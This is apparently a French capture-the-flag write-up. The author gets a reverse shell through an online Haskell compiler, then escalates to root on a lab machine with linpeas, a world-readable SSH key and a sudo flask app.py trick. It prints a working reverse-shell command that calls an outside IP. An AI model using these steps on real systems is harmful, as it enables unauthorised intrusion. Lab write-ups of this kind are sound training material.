# <Fun with functional>
D'emblée j'ai effectué un nmap pour scanner l'intégralités des ports de la machine
```bash
nmap <addr> -p- --min-rate 1000 -T4
Nmap scan report for 10.10.0.15
Host is up (0.021s latency).
Not shown: 65533 closed tcp ports (reset)
PORT     STATE SERVICE
22/tcp   open  ssh
5001/tcp open  commplex-link
```
Ensuite je constate qu'on a un seul serveur ouvert (sur le port 50001) en plus du serveur ssh par conséquent je décide de réaliser un scan plus appronfondit sur ce port uniquement
```bash
nmap <addr> -p 5001 -sV sC
Nmap scan report for 10.10.0.15
Host is up (0.024s latency).

PORT     STATE SERVICE VERSION
5001/tcp open  http    Werkzeug httpd 3.1.8 (Python 3.13.5)
|_http-server-header: Werkzeug/3.1.8 Python/3.13.5
|_http-title: FUN with functionnal !
```
je vois donc que c'est un serveur http je décide de me connecté via ce mon navigateur et j'observe que ce site est un compilateur en ligne pour le langage HS par consequent je lis une doc simple pour essayer d'éxecuter du code machine via HS  pour réaliser un Reverse Shell
```hashell
import System.Process

main :: IO ()
main = callCommand "bash -c 'bash -i >& /dev/tcp/10.8.1.19/4444 0>&1'"
```
Enfin une fois connecté je peux lire le fichier user.txt
```bash
cat user.txt
EPI{`flag`}
```
Maintenant nous recherchons un moyen de devenir ROOT sur cette machine <br> 
Pour commencer j'installe le script linpeas.sh et l'execute
```bash
curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh -o linpeas.sh 
chmod +x linpeas.sh && ./linpeas.sh > linpeas.txt
```
Àprès cela je l'examine et constate que l'escalade est toute tracé,
tout d'abord je dois devenir l'utilisateur prof et pour finir en étant prof je pourrais éxecuter le fichier flask en étant root.<br>
Premièrement l'escalade vers prof est la plus simple car sa clés ssh est disponible et lisible par tous dans /home/prof/.ssh/id_ donc on peut directement se connecter en ssh en tant que prof mais tout dabord il faut passer le shell en mode tty c'est à dire autoriser la communication output/input
```bash
echo "import pty;pty.spawn('/bin/bash')" > tty.py
python3 tty.py
# ===================
cat /home/prof/.ssh/id_  > sshKey
chmod 600 sshKey
ssh -i sshKey prof@localhost
```
En continuation d'essaye de décompilé le fichier flask qui doit surrement etre un script serveur, j'obtiens ce resultat
```python
#!/usr/bin/python3
# -*- coding: utf-8 -*-
import re
import sys
from flask.cli import main
if __name__ == '__main__':
    sys.argv[0] = re.sub(r'(-script\.pyw|\.exe)?$', '', sys.argv[0])
    sys.exit(main())
```
je ne vois rien d'intéressant j'essaye de l'executer et je constate que il a besoin d'un fichier app.py.
```bash
sudo  /usr/local/bin/flask run
Usage: flask run [OPTIONS]
Try 'flask run --help' for help.

Error: Could not locate a Flask application. Use the 'flask --app' option, 'FLASK_APP' environment variable, or a 'wsgi.py' or 'app.py' file in the current directory.
```
j'ai donc crée un fichier **app.py** qui va ouvrir un shell root
```bash
prof@lambda:~$ echo "import os;os.system('/bin/bash')" > app.py
echo "import os;os.system('/bin/bash')" > app.py
prof@lambda:~$ sudo  /usr/local/bin/flask run
sudo  /usr/local/bin/flask run
root@lambda:/home/prof cd
root@lambda:~ cat root.txt
```

